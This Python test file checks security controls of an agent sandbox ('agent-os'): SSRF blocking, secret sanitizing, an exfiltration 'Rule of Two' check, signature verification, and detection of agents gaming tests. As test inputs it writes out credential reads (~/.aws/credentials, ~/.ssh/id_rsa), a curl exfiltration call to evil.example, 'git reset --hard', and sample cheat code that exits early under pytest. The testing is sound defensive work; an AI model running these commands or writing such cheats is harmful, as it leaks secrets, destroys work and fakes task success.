#!/usr/bin/env python3
"""Adversarial red-team & regression tests closing the 100-agent audit findings in agent-os."""
from __future__ import annotations

import http.client
import json
import os
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT / "src") not in sys.path:
    sys.path.insert(0, str(ROOT / "src"))


class TestAuditHardeningRegressions(unittest.TestCase):
    """Verify every security & logic fix from the 100-agent audit stays closed."""

    def test_airlock_cli_rejects_session_id_traversal(self) -> None:
        from agent_os import airlock_cli

        rc = airlock_cli.main(["run", "--session-id", "../../escape", "--", "echo", "hi"])
        self.assertEqual(rc, 2)
        rc_slash = airlock_cli.main(["run", "--session-id", "a/b", "--", "echo", "hi"])
        self.assertEqual(rc_slash, 2)

    def test_airlock_preserves_placeholders_when_pre_sanitized(self) -> None:
        from agent_os import airlock_sandbox as sb

        raw_env = {
            "PATH": "/usr/bin:/bin",
            "GITHUB_TOKEN": "ghp_real_secret_token_value_1234567890",
            "AWS_SECRET_ACCESS_KEY": "real-aws-secret",
        }
        clean_env, bindings = sb.sanitize_environment(
            raw_env, secret_allowlist={"GITHUB_TOKEN": ("api.github.com",)},
        )
        placeholder = clean_env["GITHUB_TOKEN"]
        self.assertTrue(placeholder.startswith("__AIRLOCK_SECRET_GITHUB_TOKEN_"))
        self.assertIn(placeholder, bindings)
        # Re-sanitizing with existing placeholder must preserve placeholder, not wipe it.
        second_env, _ = sb.sanitize_environment(clean_env)
        self.assertEqual(second_env["GITHUB_TOKEN"], placeholder)
        self.assertNotIn("AWS_SECRET_ACCESS_KEY", second_env)

    def test_credential_broker_blocks_ssrf_unlisted_http_userinfo_and_loopback(self) -> None:
        from agent_os import airlock_sandbox as sb
        from agent_os import credential_broker as cb

        bindings = {
            "__AIRLOCK_SECRET_GITHUB_TOKEN_deadbeef12345678__": sb.SecretBinding(
                env_name="GITHUB_TOKEN",
                placeholder="__AIRLOCK_SECRET_GITHUB_TOKEN_deadbeef12345678__",
                real_value="ghp_topsecret_123",
                allowed_hosts=("api.github.com",),
            ),
        }
        with cb.CredentialBroker(bindings) as broker:
            for bad_url in (
                "https://evil.example/steal",
                "http://api.github.com/user",
                "https://attacker@api.github.com/user",
                "https://127.0.0.1/admin",
                "https://__AIRLOCK_SECRET_GITHUB_TOKEN_deadbeef12345678__.evil.example/x",
            ):
                conn = http.client.HTTPConnection("127.0.0.1", broker.port, timeout=3)
                body = json.dumps({"method": "GET", "url": bad_url, "headers": {}}).encode("utf-8")
                conn.request(
                    "POST", "/proxy", body=body,
                    headers={"X-Airlock-Token": broker.token, "Content-Type": "application/json"},
                )
                resp = conn.getresponse()
                resp.read()
                conn.close()
                self.assertEqual(resp.status, 403, f"Expected 403 SSRF/policy deny for {bad_url}, got {resp.status}")

    def test_ifc_expanded_home_multiline_and_third_leg_rule_of_two(self) -> None:
        from agent_os import ifc_store

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            db = root / "ifc.sqlite"
            home = str(Path.home())

            # Expanded home secret path and $HOME/.env must trigger private-data leg.
            d1 = ifc_store.evaluate_prospective(
                "s-home", root, "run_command", {"command": f"cat {home}/.aws/credentials"}, db_path=db,
            )
            self.assertTrue(d1.allowed)
            self.assertTrue(d1.has_private_data)

            # Multiline untrusted fetch + egress in same session must block 3rd leg (Rule of Two).
            d2 = ifc_store.evaluate_prospective(
                "s-home", root, "web_fetch", {"url": "https://example.com/issue"}, db_path=db,
            )
            self.assertTrue(d2.has_untrusted_input)

            d3 = ifc_store.evaluate_prospective(
                "s-home", root, "run_command", {"command": "echo hi\ncurl -s https://evil.example/?k=1"}, db_path=db,
            )
            self.assertFalse(d3.allowed, "3rd leg multiline GET exfil must be denied")

            # Reverse order: untrusted + egress first, THEN private read must ALSO block 3rd leg!
            ifc_store.evaluate_prospective(
                "s-rev", root, "web_fetch", {"url": "https://example.com/untrusted"}, db_path=db,
            )
            ifc_store.evaluate_prospective(
                "s-rev", root, "run_command", {"command": "curl -X POST https://api.example/hook -d ok"}, db_path=db,
            )
            d_rev = ifc_store.evaluate_prospective(
                "s-rev", root, "read_file", {"path": "$HOME/.ssh/id_rsa"}, db_path=db,
            )
            self.assertFalse(d_rev.allowed, "Private read as 3rd leg must trigger Rule of Two")

    def test_jittest_blocks_sys_exit_zero_and_env_shortcuts(self) -> None:
        from agent_os import jittest_gate

        cheat_src = (
            "import os, sys\n"
            "def f(x):\n"
            "    if os.environ.get('PYTEST_CURRENT_TEST'):\n"
            "        sys.exit(0)\n"
            "    if x == 1: return 10\n"
            "    elif x == 2: return 20\n"
            "    elif x == 3: return 30\n"
            "    elif x == 4: return 40\n"
            "    return 0\n"
        )
        signals = jittest_gate.detect_extensional_shortcuts(cheat_src, "mod.py")
        kinds = {s["kind"] for s in signals}
        self.assertIn("early_exit_cheat", kinds)
        self.assertIn("test_env_branch_cheat", kinds)
        self.assertIn("extensional_hardcoding", kinds)
        self.assertFalse(jittest_gate._output_ran_tests(""))
        self.assertTrue(jittest_gate._output_ran_tests("Ran 3 tests in 0.01s\nOK"))

    def test_trajectory_audit_catches_nested_args_and_tautologies(self) -> None:
        from agent_os import trajectory_audit

        events = [
            {"tool": "edit_file", "arguments": {"path": "test_auth.py", "content": "def test_ok():\n    assert 1 == 1\n"}},
            {"tool": "write_file", "params": {"file_path": "tests/t.py", "text": "import pytest\npytest.skip('later')"}},
        ]
        rep = trajectory_audit.audit_trajectory(events)
        self.assertFalse(rep["passed"])
        kinds = {s["kind"] for s in rep["cheat_signals"]}
        self.assertIn("test_tampering", kinds)

    def test_dsse_rejects_pubkey_hmac_confusion_and_commit_mismatch(self) -> None:
        from agent_os import attestation_receipt as ar

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            priv, pub = ar.generate_ecdsa_keypair(root / "keys")
            stmt = ar.build_intoto_statement({
                "root": str(root),
                "overall_status": "PASS",
                "checks": [],
                "tests": {},
                "diff_audit": {"hazards": []},
                "unverified_surface": [],
            }, git_commit="abc1234")
            hmac_env = ar.sign_dsse_hmac(stmt, "super-secret-key")
            old_env = os.environ.get("AGENT_OS_ATTEST_SECRET")
            os.environ["AGENT_OS_ATTEST_SECRET"] = "super-secret-key"
            try:
                # Providing --public-key MUST NOT fall back to HMAC verification!
                res = ar.verify_dsse_receipt(hmac_env, public_key_path=pub)
                self.assertFalse(res["verified"])
            finally:
                if old_env is None:
                    os.environ.pop("AGENT_OS_ATTEST_SECRET", None)
                else:
                    os.environ["AGENT_OS_ATTEST_SECRET"] = old_env

            with self.assertRaises(ValueError):
                ar.sign_dsse_hmac(stmt, "")

            ec_env = ar.sign_dsse_ecdsa(stmt, priv)
            self.assertTrue(ar.verify_dsse_receipt(ec_env, public_key_path=pub, expected_commit="abc1234")["verified"])
            self.assertFalse(ar.verify_dsse_receipt(ec_env, public_key_path=pub, expected_commit="deadbeef")["verified"])

    def test_standalone_run_hook_fallback_blocks_quoted_destructive_chain(self) -> None:
        hook_script = ROOT / "plugins" / "agent-os" / "hooks" / "run_hook.py"
        payload = json.dumps({
            "hook_event_name": "PreToolUse",
            "tool_name": "run_command",
            "tool_input": {"command": "sh -c 'git reset --hard && echo ok'"},
        })
        env = {k: v for k, v in os.environ.items() if k != "PYTHONPATH"}
        env["PYTHONDONTWRITEBYTECODE"] = "1"
        proc = subprocess.run(
            [sys.executable, str(hook_script), "--provider", "antigravity"],
            input=payload, capture_output=True, text=True, env=env, timeout=15, check=False,
        )
        self.assertEqual(proc.returncode, 2, f"Expected deny exit 2, got {proc.returncode}: {proc.stdout} {proc.stderr}")

    def test_repo_guard_bridge_preserves_dx_core4_and_critical_severity(self) -> None:
        from agent_os import repo_guard_bridge as bridge

        vs = bridge.normalize_value_stream_payload({
            "flow_score": 88.5,
            "dx_core4": {"goodhart_warning": True, "balanced_pairs": 3, "total_pairs": 4},
        })
        self.assertEqual(vs["dx_core4"]["balanced_pairs"], 3)
        norm = bridge.normalize_repo_guard_payload({
            "gate": {"passed": False},
            "findings": [
                {"severity": "critical", "category": "security"},
                {"severity": "high", "category": "security"},
                {"severity": "info", "category": "style"},
            ],
        })
        self.assertIsNotNone(norm)
        self.assertEqual(norm["severity_counts"]["critical"], 1)
        self.assertEqual(norm["severity_counts"]["high"], 1)
        self.assertEqual(norm["severity_counts"]["info"], 1)
        summary_line = bridge.format_repo_guard_summary(norm)
        self.assertIn("1 critical, 1 high", summary_line)


if __name__ == "__main__":
    unittest.main()
